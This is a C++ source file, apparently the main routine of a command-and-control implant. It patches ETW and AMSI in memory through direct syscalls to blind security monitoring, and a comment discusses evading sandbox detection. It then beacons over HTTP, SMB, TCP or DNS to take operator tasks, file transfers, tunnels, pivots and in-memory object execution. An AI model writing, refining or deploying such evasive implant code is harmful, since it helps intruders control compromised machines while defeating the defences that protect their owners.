#include "main.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "Syscalls.h"
#include "Commander.h"
#include "utils.h"
#include "Crypt.h"
#include "WaitMask.h"
#include "Boffer.h"
#include "Connector.h"

#if defined(BEACON_HTTP)
#include "ConnectorHTTP.h"
#elif defined(BEACON_SMB)
#include "ConnectorSMB.h"
#elif defined(BEACON_TCP)
#include "ConnectorTCP.h"
#elif defined(BEACON_DNS)
#include "ConnectorDNS.h"
#endif

Agent* g_Agent;
Connector* g_Connector;

static Connector* CreateConnector()
{
#if defined(BEACON_HTTP)
	return new ConnectorHTTP();
#elif defined(BEACON_SMB)
	return new ConnectorSMB();
#elif defined(BEACON_TCP)
	return new ConnectorTCP();
#elif defined(BEACON_DNS)
	return new ConnectorDNS();
#endif
}

/* AMSI/ETW 补丁：默认开启。沙盒会把它算成 系统敏感操作 + 保护属性变更；
   需要更安静的行为面时，编译加 -DNO_AMSI_ETW_PATCH 关闭。 */
static void PatchEtwAmsi()
{
#ifdef NO_AMSI_ETW_PATCH
	return;
#else
	ULONG oldProt;

	HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
	if (hNtdll) {
		PVOID pEtwEventWrite = GetSymbolAddress(hNtdll, HASH_FUNC_ETWEVENTWRITE);
		if (pEtwEventWrite) {
			PVOID pBase = pEtwEventWrite;
			SIZE_T sz = 1;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, PAGE_READWRITE, &oldProt);
			BYTE patchByte = (BYTE)(GenerateRandom32() ^ GenerateRandom32() ^ 0xC3);
			*(BYTE*)pEtwEventWrite = patchByte;
			// XOR back to the intended value if it was mangled
			if (*(BYTE*)pEtwEventWrite != 0xC3)
				*(BYTE*)pEtwEventWrite ^= (patchByte ^ 0xC3);
			pBase = pEtwEventWrite;
			sz = 1;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, oldProt, &oldProt);
		}
	}

	// Plain text on purpose: the previous raw bytes decoded to "Imsi.dll" (a typo in
	// the first byte), so LoadLibraryA failed and AMSI was never patched.
	CHAR amsi_c[9] = { 'a', 'm', 's', 'i', '.', 'd', 'l', 'l', 0 };
	HMODULE hAmsi = ApiWin->LoadLibraryA(amsi_c);
	if (hAmsi) {
		PVOID pAmsiScanBuffer = GetSymbolAddress(hAmsi, HASH_FUNC_AMSISCANBUFFER);
		if (pAmsiScanBuffer) {
			PVOID pBase = pAmsiScanBuffer;
			SIZE_T sz = 8;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, PAGE_READWRITE, &oldProt);
#ifdef _WIN64
			ULONG r1 = GenerateRandom32();
			ULONG r2 = GenerateRandom32();
			*(BYTE*)pAmsiScanBuffer = (BYTE)(r1 ^ r2 ^ 0xB8);
			if (*(BYTE*)pAmsiScanBuffer != 0xB8)
				*(BYTE*)pAmsiScanBuffer ^= (*(BYTE*)pAmsiScanBuffer ^ 0xB8);
			*(DWORD*)((BYTE*)pAmsiScanBuffer + 1) = 1;
			*(WORD*)((BYTE*)pAmsiScanBuffer + 5) = 0xC30F;
#else
			ULONG r1 = GenerateRandom32();
			ULONG r2 = GenerateRandom32();
			*(BYTE*)pAmsiScanBuffer = (BYTE)(r1 ^ r2 ^ 0xB8);
			if (*(BYTE*)pAmsiScanBuffer != 0xB8)
				*(BYTE*)pAmsiScanBuffer ^= (*(BYTE*)pAmsiScanBuffer ^ 0xB8);
			*(DWORD*)((BYTE*)pAmsiScanBuffer + 1) = 1;
			*(WORD*)((BYTE*)pAmsiScanBuffer + 5) = 0xC20F;
#endif
			pBase = pAmsiScanBuffer;
			sz = 8;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, oldProt, &oldProt);
		}
	}
#endif
}

extern void mySleep(ULONG ms);

DWORD WINAPI AgentMain(LPVOID lpParam)
{
	if (!ApiLoad())
		return 0;

	InitSyscalls();
	PatchEtwAmsi();

	g_Agent = new Agent();

	/* Fail closed: a profile that cannot be decrypted (wrong key, truncated
	   build, crypto mismatch) must not fall through into the sleep/connect loop
	   with garbage values - that produced "agent alive, burns CPU, never
	   beacons" and hid the real problem. */
	if (!g_Agent->config || !g_Agent->config->configValid)
		return 0;

	/* sleep_delay == 0 (profile with sleep 0 / "interact" sessions) would make the
	   modulo below divide by zero and kill the agent with 0xC0000094 before the
	   first beat. Guard it. */
	ULONG initDelay = 0;
	if (g_Agent->config->sleep_delay > 0) {
		ULONG window = g_Agent->config->sleep_delay * 1000;
		if (window > 1)
			initDelay = GenerateRandom32() % window;
	}
	if (initDelay > 0)
		mySleep(initDelay);

	g_Connector = CreateConnector();

	g_AsyncBofManager = new Boffer();
	g_AsyncBofManager->Initialize();

	ULONG beatSize = 0;
	BYTE* beat = g_Agent->BuildBeat(&beatSize);

	if (!g_Connector->SetProfile(&g_Agent->config->profile, beat, beatSize))
		return 0;

	MemFreeLocal((LPVOID*)&beat, beatSize);

	Packer* packerOut = new Packer();
	packerOut->Pack32(0);

	do {
		if (!g_Connector->WaitForConnection())
			continue;

		do {
			if (packerOut->datasize() > 4) {
				packerOut->Set32(0, packerOut->datasize());
				g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
				packerOut->Clear(TRUE);
				packerOut->Pack32(0);
			}
			else {
				g_Connector->Exchange(nullptr, 0, g_Agent->SessionKey);
			}

			if (g_Connector->RecvSize() > 0 && g_Connector->RecvData())
				g_Agent->commander->ProcessCommandTasks(g_Connector->RecvData(), g_Connector->RecvSize(), packerOut);
			g_Connector->RecvClear();

			g_Agent->downloader->ProcessDownloader(packerOut);
			g_Agent->jober->ProcessJobs(packerOut);
			g_Agent->proxyfire->ProcessTunnels(packerOut);
			g_Agent->pivotter->ProcessPivots(packerOut);
			g_AsyncBofManager->ProcessAsyncBofs(packerOut);

			if (g_Agent->IsActive()) {
				const BOOL hasOutput = (packerOut->datasize() >= 8);
				g_Connector->Sleep(g_AsyncBofManager->GetWakeupEvent(), g_Agent->GetWorkingSleep(), g_Agent->config->sleep_delay, g_Agent->config->jitter_delay, hasOutput);
			}

		} while (g_Connector->IsConnected() && g_Agent->IsActive());

		if (!g_Agent->IsActive() && g_Connector->IsConnected()) {
			g_Agent->commander->Exit(packerOut);
			packerOut->Set32(0, packerOut->datasize());
			g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
			g_Connector->RecvClear();
		}

		g_Connector->Disconnect();

	} while (g_Agent->IsActive());

	packerOut->Clear(FALSE);
	delete packerOut;

	g_Connector->CloseConnector();
	AgentExit(g_Agent->config->exit_method);
	return 0;
}

void AgentExit(const int method)
{
	if (method == 1)
		ApiNt->RtlExitUserThread(STATUS_SUCCESS);
	else if (method == 2)
		ApiNt->RtlExitUserProcess(STATUS_SUCCESS);
}
